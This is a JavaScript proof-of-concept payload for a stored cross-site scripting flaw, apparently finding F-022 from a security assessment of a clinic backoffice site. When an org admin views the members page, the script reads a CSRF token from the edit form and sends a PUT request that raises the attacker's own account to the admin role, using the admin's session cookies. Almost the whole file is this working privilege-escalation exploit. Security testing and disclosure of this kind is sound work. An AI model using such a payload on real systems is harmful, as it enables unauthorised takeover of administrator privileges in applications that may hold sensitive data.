/* F-022 Stored XSS PoC payload - role escalation
 * Runs in the org-admin's session origin (clinic.onestep.co) when they load
 * /backoffice/v1/<org>/members/ and DataTables renders the planted firstName.
 *
 * Effect: PUTs role=admin on the attacker's own User record via the backoffice
 * edit_member endpoint, using the admin's session cookies automatically.
 */
(async () => {
  const ATTACKER_UUID = '019e1ce5-8f80-7ddb-8678-0a07494e24f7';
  const ORG = 'hackstack';
  const BASE = '/backoffice/v1/' + ORG + '/members/edit_member/api/?uuid=' + ATTACKER_UUID;
  const log = (k, v) => {
    try { localStorage.setItem('xss_' + k, v); } catch (e) {}
    try { console.log('[xss-poc]', k, v); } catch (e) {}
  };

  try {
    log('start', new Date().toISOString());

    // 1. GET the edit-member form HTML to extract a valid CSRF token bound to
    //    the admin's session.
    const formResp = await fetch(BASE, {
      credentials: 'include',
      headers: { 'HX-Request': 'true' }
    });
    const formHtml = await formResp.text();
    const csrfMatch = formHtml.match(/name="csrf_token"[^>]+value="([^"]+)"/);
    if (!csrfMatch) {
      log('error', 'no-csrf');
      return;
    }
    const csrf = csrfMatch[1];
    log('csrf', csrf.slice(0, 20) + '...');

    // 2. PUT the form with role=admin.
    const body = new URLSearchParams();
    body.append('csrf_token', csrf);
    body.append('full_name', 'Demo Clinician');
    body.append('role', 'admin');
    body.append('save', '');

    const putResp = await fetch(BASE, {
      method: 'PUT',
      credentials: 'include',
      headers: {
        'Content-Type': 'application/x-www-form-urlencoded',
        'HX-Request': 'true'
      },
      body: body.toString()
    });
    log('put_status', putResp.status.toString());

    if (putResp.ok) {
      log('result', 'escalated_to_admin@' + new Date().toISOString());
      // Visible marker on the page for screenshots.
      document.title = '[XSS] role=admin granted to ' + ATTACKER_UUID;
    } else {
      log('result', 'failed: ' + putResp.status);
    }
  } catch (e) {
    log('exception', (e && e.message) || String(e));
  }
})();
